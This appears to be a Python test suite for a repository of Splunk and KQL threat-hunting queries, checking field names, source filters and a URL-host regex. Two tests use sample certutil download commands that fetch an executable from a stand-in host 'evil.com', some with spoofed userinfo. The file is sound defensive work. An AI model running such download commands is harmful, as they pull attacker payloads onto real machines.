"""Run: python tests/test_hunts.py (also works under pytest)."""
import re
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SPL = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()


def url_hosts(cmd):
    line = next(l for l in SPL.splitlines() if "rex field=url_text" in l)
    pat = re.search(r'max_match=0 "(.*)"\s*$', line).group(1).replace('\\"', '"')
    return re.findall(pat.replace("(?<url_host>", "(?P<url_host>"), cmd.replace('"', ""))


def test_plain_url():
    assert url_hosts("certutil -urlcache -f http://evil.com/a.exe a") == ["evil.com"]


def test_userinfo_does_not_hide_real_host():
    assert url_hosts("certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a") == ["evil.com"]
    assert url_hosts("certutil -f http://internal-ca.corp.local:80@evil.com/a a") == ["evil.com"]


def test_kerberoast_has_no_dead_threshold():
    spl = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
    assert "min_total_tgs" not in spl


def test_docs_use_current_field_names():
    assert "AppId" not in (ROOT / "kql/initial-access/suspicious-oauth-app-consent.md").read_text()
    md = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.md").read_text()
    assert "1. Check if `Account_Name`" not in md and "min_total_tgs" not in md


def test_remote_exec_reads_classic_4688_fields():
    spl = (ROOT / "spl/lateral-movement/remote-exec-wmi-winrm-psexec.spl").read_text()
    parent = re.search(r"parent_proc = .*", spl).group(0)
    child = re.search(r"child_proc  = .*", spl).group(0)
    assert "Creator_Process_Name" in parent and "New_Process_Name" in child


def test_sched_task_account_exclusions_use_domain_prefix():
    kql = (ROOT / "kql/persistence/suspicious-scheduled-task-user-path.kql").read_text()
    block = re.search(r"let ExcludedAccounts = dynamic\(\[(.*?)\]\)", kql, re.S).group(1)
    names = re.findall(r'"([^"]*)"', block)
    assert names and all(n.upper().startswith("NT AUTHORITY\\\\") for n in names), names


SPL_FILES = sorted((ROOT / "spl").rglob("*.spl"))
# classic (renderXml=false) field -> accepted XML (renderXml=true) names
CLASSIC_TO_XML = {
    "Ticket_Encryption_Type": ("TicketEncryptionType",),
    "Service_Name": ("ServiceName",),
    "Account_Name": ("TargetUserName", "SubjectUserName"),
    "Client_Address": ("IpAddress",),
    "New_Process_Name": ("NewProcessName",),
    "Creator_Process_Name": ("ParentProcessName",),
    "Process_Command_Line": ("CommandLine",),
}


def test_spl_hunts_filter_on_source_not_sourcetype():
    # Only Windows event-log hunts: their add-on moved the channel into `source`. IIS logs keep ms:iis:* sourcetypes.
    for f in (f for f in SPL_FILES if "EventCode" in f.read_text()):
        assert "sourcetype=" not in f.read_text(), f.name
    kerb = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
    remote = (ROOT / "spl/lateral-movement/remote-exec-wmi-winrm-psexec.spl").read_text()
    assert 'source="*WinEventLog:Security"' in kerb
    assert 'source="*WinEventLog:Security"' in remote and 'source="*Sysmon/Operational"' in remote


def test_spl_hunts_accept_xml_field_names():
    for f in SPL_FILES:
        text = f.read_text()
        for classic, xml in CLASSIC_TO_XML.items():
            if re.search(rf"\b{classic}\b", text):
                assert any(re.search(rf"\b{x}\b", text) for x in xml), (f.name, classic)


def test_kerberoast_base_search_keeps_rc4_prefilter():
    kerb = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
    base = kerb.split("\n|", 1)[0]  # everything before the first pipe = indexed search
    assert "(Ticket_Encryption_Type=0x17 OR TicketEncryptionType=0x17)" in base


def test_remote_exec_time_label_is_not_hardcoded_utc():
    remote = (ROOT / "spl/lateral-movement/remote-exec-wmi-winrm-psexec.spl").read_text()
    assert 'UTC"' not in remote and "%Z" in remote


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError:
                failed += 1
                print("FAIL", name)
    raise SystemExit(failed)
